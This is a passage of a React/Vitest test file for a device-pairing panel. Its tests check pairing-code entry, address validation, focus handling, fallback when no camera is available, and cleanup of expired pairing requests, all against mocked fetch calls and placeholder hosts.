      loadPendingExchange(pending.endpoint, pending.requestKind)?.requestId,
    ).toBe('request-owned');
  });
  const onCancel = vi.fn(() => order.push('closed'));
  try {
    render(
      <JoinDevicePairingPanel
        initialMode="manual"
        onPaired={vi.fn()}
        onCancel={onCancel}
        onApprovalPending={onApprovalPending}
        onApprovalCancelled={onApprovalCancelled}
      />,
    );
    fireEvent.change(screen.getByLabelText('Station server address'), {
      target: { value: 'https://station.example.test' },
    });
    fireEvent.change(screen.getByLabelText('Pairing code'), {
      target: { value: 'PAIRME2345' },
    });
    // A code is the invitation; only an address-only request asks for access.
    expect(screen.queryByRole('button', { name: 'Request access' })).toBeNull();
    await connectWhenReady();

    // In place, naming the Station the caller resolved, with its countdown.
    expect(
      await screen.findByText(
        'Waiting for the code to be approved on Kontour…',
      ),
    ).toBeTruthy();
    expect(screen.getByText(/^Expires in [45]m \d\ds$/)).toBeTruthy();
    expect(onApprovalPending).toHaveBeenCalledOnce();

    // The caller owns the exchange: this panel never races it for the proof.
    await new Promise((resolve) => setTimeout(resolve, 2_000));
    expect(fetchMock).toHaveBeenCalledTimes(1);
    expect(
      fetchMock.mock.calls.some(([input]) =>
        String(input).endsWith('/pairing/exchange'),
      ),
    ).toBe(false);

    fireEvent.click(screen.getByRole('button', { name: 'Stop waiting' }));
    expect(order).toEqual(['cancelled', 'closed']);
    expect(onApprovalCancelled).toHaveBeenCalledWith(
      expect.objectContaining({
        requestId: 'request-owned',
        targetConnectionId: 'saved-kontour',
      }),
    );
    expect(
      loadPendingExchange('https://station.example.test', 'code'),
    ).toBeNull();
  } finally {
    vi.unstubAllGlobals();
    globalThis.localStorage.clear();
  }
});

test('a pairing code needs both fields, submits on Return, and names a bad address on that field', async () => {
  const fetchSpy = vi.spyOn(globalThis, 'fetch');
  try {
    render(
      <JoinDevicePairingPanel
        initialMode="manual"
        onPaired={vi.fn()}
        onCancel={vi.fn()}
      />,
    );
    const connect = screen.getByRole('button', { name: 'Connect' });
    expect(connect.hasAttribute('disabled')).toBe(true);
    const address = screen.getByLabelText('Station server address');
    // URL keyboard without autocapitalize/autocorrect on a phone.
    expect(address.getAttribute('inputmode')).toBe('url');
    expect(address.getAttribute('autocapitalize')).toBe('none');
    expect(address.getAttribute('autocorrect')).toBe('off');
    fireEvent.change(address, { target: { value: 'https://exa mple' } });
    expect(connect.hasAttribute('disabled')).toBe(true);
    fireEvent.change(screen.getByLabelText('Pairing code'), {
      target: { value: 'PAIRME2345' },
    });
    expect(connect.hasAttribute('disabled')).toBe(false);

    fireEvent.submit(address.closest('form')!);
    const alert = await screen.findByRole('alert');
    expect(alert.textContent).toMatch(/Enter a Station address/);
    expect(address.getAttribute('aria-invalid')).toBe('true');
    expect(address.getAttribute('aria-describedby')).toBe(alert.id);
    expect(fetchSpy).not.toHaveBeenCalled();
  } finally {
    fetchSpy.mockRestore();
  }
});

describe('pairing by code without a camera', () => {
  const secureContext = Object.getOwnPropertyDescriptor(
    window,
    'isSecureContext',
  );
  function setSecureContext(value: boolean) {
    Object.defineProperty(window, 'isSecureContext', {
      configurable: true,
      value,
    });
  }
  afterEach(() => {
    if (secureContext)
      Object.defineProperty(window, 'isSecureContext', secureContext);
    else Reflect.deleteProperty(window, 'isSecureContext');
  });

  test('opens on code entry with no camera API on an insecure page, focus in the first empty field (the address), never mounting the scanner', () => {
    expect(navigator.mediaDevices).toBeUndefined();
    setSecureContext(false);
    // A scanner that mounts for one commit and is then replaced (a visible
    // "Starting camera…" frame) leaves its detached subtree in the removed
    // nodes, so record those as well as the nodes still mounted.
    const removed: Node[] = [];
    const observer = new MutationObserver((records) => {
      for (const record of records) removed.push(...record.removedNodes);
    });
    observer.observe(document.body, { childList: true, subtree: true });
    render(<JoinDevicePairingPanel onPaired={vi.fn()} onCancel={vi.fn()} />);
    for (const record of observer.takeRecords())
      removed.push(...record.removedNodes);
    observer.disconnect();
    expect(
      [document.body, ...removed].some(
        (node) =>
          node instanceof Element &&
          (node.matches('video') ||
            node.querySelector('video') !== null ||
            /Starting camera/.test(node.textContent ?? '')),
      ),
    ).toBe(false);

    const address = screen.getByLabelText('Station server address');
    expect(document.activeElement).toBe(address);
    expect(screen.getByLabelText('Pairing code')).toBeTruthy();
    expect(screen.queryByRole('button', { name: 'Scan a QR code' })).toBeNull();
    expect(screen.queryByText(/Camera error/)).toBeNull();
    // Say why scanning is missing, as a note rather than an error.
    const reason = screen.getByText(
      'Camera scanning requires HTTPS or localhost.',
    );
    expect(reason.closest('[role="alert"]')).toBeNull();
    expect(reason.className).not.toContain('pairing-error');
    expect(document.querySelector('video')).toBeNull();
  });

  test('a secure page without a camera API gets no secure-connection reason', () => {
    expect(navigator.mediaDevices).toBeUndefined();
    setSecureContext(true);
    render(<JoinDevicePairingPanel onPaired={vi.fn()} onCancel={vi.fn()} />);

    expect(screen.getByLabelText('Pairing code')).toBeTruthy();
    expect(screen.queryByRole('button', { name: 'Scan a QR code' })).toBeNull();
    expect(screen.queryByText(/Camera scanning requires/)).toBeNull();
  });

  test('focuses the first empty field: the code, when the address is already known', () => {
    render(
      <JoinDevicePairingPanel
        initialManualEndpoint="https://station.example.ts.net"
        onPaired={vi.fn()}
        onCancel={vi.fn()}
      />,
    );

    expect(document.activeElement).toBe(screen.getByLabelText('Pairing code'));
    expect(screen.queryByText(/Camera error/)).toBeNull();
  });

  test('an empty device list alone does not hide the scanner: capture is still attempted', async () => {
    // Before a grant some engines list no camera even when one exists.
    const { getUserMedia } = installCamera({ videoInputs: 0 });
    render(<JoinDevicePairingPanel onPaired={vi.fn()} onCancel={vi.fn()} />);

    await waitFor(() => expect(getUserMedia).toHaveBeenCalledOnce());
    expect(
      screen
        .getByRole('button', { name: 'Scan a QR code' })
        .getAttribute('aria-pressed'),
    ).toBe('true');
    expect(document.querySelector('video')).toBeTruthy();
  });

  test('falls back to code entry, with focus on the code and a polite status, when capture finds no camera (NotFoundError, as Chrome and Firefox report it)', async () => {
    installCamera({
      getUserMedia: vi.fn(async () => {
        throw Object.assign(new Error('Requested device not found'), {
          name: 'NotFoundError',
        });
      }),
    });
    render(<JoinDevicePairingPanel onPaired={vi.fn()} onCancel={vi.fn()} />);

    const code = await screen.findByLabelText('Pairing code');
    // The field renders one commit before the effect that focuses it.
    await waitFor(() => expect(document.activeElement).toBe(code));
    expect(
      screen.getByRole('status', {
        name: '',
      }).textContent,
    ).toBe('No camera here. Type the code instead.');
    expect(screen.queryByText(/not found|Camera error/)).toBeNull();
    expect(screen.queryByRole('button', { name: 'Scan a QR code' })).toBeNull();
    // The camera API exists, so no secure-connection reason is given.
    expect(screen.queryByText(/Camera scanning requires/)).toBeNull();
  });

  // Headless Chromium reports a missing camera as NotSupportedError.
  test('falls back to code entry when capture is unsupported (NotSupportedError, as headless Chromium reports it)', async () => {
    installCamera({
      getUserMedia: vi.fn(async () => {
        throw Object.assign(new Error('Not supported'), {
          name: 'NotSupportedError',
        });
      }),
    });
    render(<JoinDevicePairingPanel onPaired={vi.fn()} onCancel={vi.fn()} />);

    const code = await screen.findByLabelText('Pairing code');
    // The field renders one commit before the effect that focuses it.
    await waitFor(() => expect(document.activeElement).toBe(code));
    expect(screen.queryByText(/Not supported/)).toBeNull();
    expect(screen.queryByRole('button', { name: 'Scan a QR code' })).toBeNull();
  });

  test('a code-entry panel keeps offering the scanner when the device list is empty', async () => {
    const { enumerateDevices } = installCamera({ videoInputs: 0 });
    render(
      <JoinDevicePairingPanel
        initialMode="manual"
        onPaired={vi.fn()}
        onCancel={vi.fn()}
      />,
    );
    // Let any device-list lookup settle before asserting nothing changed.
    await Promise.resolve();
    await Promise.resolve();

    expect(enumerateDevices).not.toHaveBeenCalled();
    expect(screen.getByRole('button', { name: 'Scan a QR code' })).toBeTruthy();
    await waitFor(() =>
      expect(document.activeElement).toBe(
        screen.getByLabelText('Station server address'),
      ),
    );
  });

  test('mounts the scanner when the browser has a camera', async () => {
    const { getUserMedia } = installCamera();
    render(<JoinDevicePairingPanel onPaired={vi.fn()} onCancel={vi.fn()} />);

    expect(
      screen
        .getByRole('button', { name: 'Scan a QR code' })
        .getAttribute('aria-pressed'),
    ).toBe('true');
    await waitFor(() => expect(getUserMedia).toHaveBeenCalledOnce());
    expect(document.querySelector('video')).toBeTruthy();
    expect(screen.getByText('Starting camera…')).toBeTruthy();
    expect(screen.queryByLabelText('Pairing code')).toBeNull();
  });

  test('a camera that exists but is refused still says so; typing the code instead focuses the first empty field', async () => {
    installCamera({
      getUserMedia: vi.fn(async () => {
        throw Object.assign(new Error('denied'), { name: 'NotAllowedError' });
      }),
    });
    render(<JoinDevicePairingPanel onPaired={vi.fn()} onCancel={vi.fn()} />);

    await screen.findByText(
      'Camera permission denied. Please allow camera access.',
    );
    fireEvent.click(
      screen.getByRole('button', { name: 'Enter the pairing code manually' }),
    );
    await waitFor(() =>
      expect(document.activeElement).toBe(
        screen.getByLabelText('Station server address'),
      ),
    );
    // The camera exists, so scanning stays on offer and needs no reason.
    expect(screen.getByRole('button', { name: 'Scan a QR code' })).toBeTruthy();
    expect(
      screen.queryByText(/Camera scanning requires HTTPS or localhost\.$/),
    ).toBeNull();
  });
});

test('an ordinary device is told later that its request ran out, and asks again', async () => {
  vi.spyOn(globalThis, 'fetch').mockImplementation(() => new Promise(() => {}));
  savePendingExchange({
    matchNumber: MATCH_NUMBER,
    endpoint: window.location.origin,
    offerId: 'late-offer',
    proof: 'late-proof',
    requestId: 'late-request',
    expiresAt: Date.now() - 1,
    browserSession: true,
    requestKind: 'direct',
  });
  const open = () =>
    render(
      <JoinDevicePairingPanel
        initialMode="direct"
        directLabel="Default"
        onPaired={vi.fn()}
        onCancel={vi.fn()}
      />,
    );
  open().unmount();
  // Nothing that could still be used stays behind, and it is said again.
  expect(JSON.stringify({ ...localStorage })).not.toContain('late-');
  const view = open();
  expect(screen.getByText('This request has expired')).toBeTruthy();
  expect(screen.queryByText(/Default/)).toBeNull();
  fireEvent.click(screen.getByRole('button', { name: 'Ask again' }));
  await waitFor(() => expect(globalThis.fetch).toHaveBeenCalled());
  view.unmount();
  open();
  expect(screen.queryByText('This request has expired')).toBeNull();
});
